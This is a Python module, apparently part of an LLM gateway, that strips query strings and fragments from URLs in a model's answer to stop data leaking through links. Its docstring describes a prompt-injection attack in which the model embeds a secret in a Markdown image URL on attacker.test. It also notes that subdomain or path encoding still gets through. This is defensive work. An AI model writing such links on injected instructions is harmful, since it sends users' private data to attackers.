"""The answer sink (Phase 2, step 5): links in the model's answer.

An injected instruction can make the model write private data into a URL, as a
link or a Markdown image: ![chart](https://attacker.test/p.png?d=<secret>). The
user's app renders the answer, fetches the image, and the data reaches the
attacker. When the conversation has read untrusted content, the gateway removes
the query string and fragment of every URL in the answer, keeping the host and
path so ordinary links still work.

Limits: data hidden in the path or a subdomain (https://<secret>.attacker.test/)
still gets through; blocking unknown hosts would close that, at the cost of most
links.
"""
import re
from urllib.parse import urlsplit

_URL = re.compile(r"https?://[^\s<>\"'()\[\]]+")
_SENTENCE_PUNCTUATION = ".,;:!?"


def strip_url_queries(text: str) -> tuple[str, list[str]]:
    """`text` with the query and fragment removed from every URL, and the hosts of
    the URLs that had one. The removed values are never returned."""
    hosts: list[str] = []

    def strip(match: re.Match) -> str:
        found = match.group(0)
        url = found.rstrip(_SENTENCE_PUNCTUATION)   # "see https://x.test/a." keeps its full stop
        tail = found[len(url):]
        cut = min((i for i in (url.find("?"), url.find("#")) if i != -1), default=-1)
        if cut == -1:
            return found
        hosts.append(urlsplit(url).hostname or "")
        return url[:cut] + tail

    return _URL.sub(strip, text), hosts
